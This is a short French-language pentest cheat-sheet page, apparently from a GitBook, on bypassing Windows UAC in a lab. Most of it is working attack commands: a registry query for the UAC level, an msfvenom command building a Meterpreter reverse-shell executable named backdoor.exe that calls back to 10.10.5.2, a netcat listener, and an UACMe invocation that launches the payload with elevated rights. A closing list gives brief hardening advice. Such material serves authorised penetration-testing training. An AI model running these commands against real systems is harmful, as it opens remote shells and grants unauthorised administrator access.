---
description: >-
  Vérifier le niveau UAC et tester un contournement dans un environnement
  Windows autorisé.
icon: user-shield
---

# Contournement UAC

{% hint style="info" %}
L'UAC limite l'élévation automatique des actions administratives. Un contournement UAC n'est utile que si l'utilisateur possède déjà un contexte administrateur filtré ou une configuration faible.
{% endhint %}

## Vérification du niveau UAC

```powershell
(Get-ItemProperty -Path "HKLM:/SOFTWARE/Microsoft/Windows/CurrentVersion/Policies/System").ConsentPromptBehaviorAdmin
```

Valeurs utiles:

| Valeur | Interprétation                          |
| ------ | --------------------------------------- |
| `0`    | Aucune invite UAC                       |
| `1`    | Élévation silencieuse selon le contexte |
| `2`    | Invite classique                        |
| `5`    | Mode plus strict                        |

<figure><img src="../../.gitbook/assets/image (609).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (610).png" alt="" width="563"><figcaption></figcaption></figure>

## Préparation d'un payload de lab

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.2 LPORT=1234 -f exe > backdoor.exe
```

```bash
rlwrap nc -nlvp 1234
```

## Exécution avec UACMe

{% embed url="https://github.com/hfiref0x/UACME" %}

```powershell
./Akagi64.exe 23 C:/Temp/backdoor.exe
```

<figure><img src="../../.gitbook/assets/image (611).png" alt=""><figcaption></figcaption></figure>

## À retenir

* Un bypass UAC ne remplace pas une vraie élévation depuis un utilisateur standard.
* Vérifier d'abord le niveau UAC et le contexte du token.
* Corriger en appliquant un niveau UAC strict et en évitant les sessions administrateur exposées.
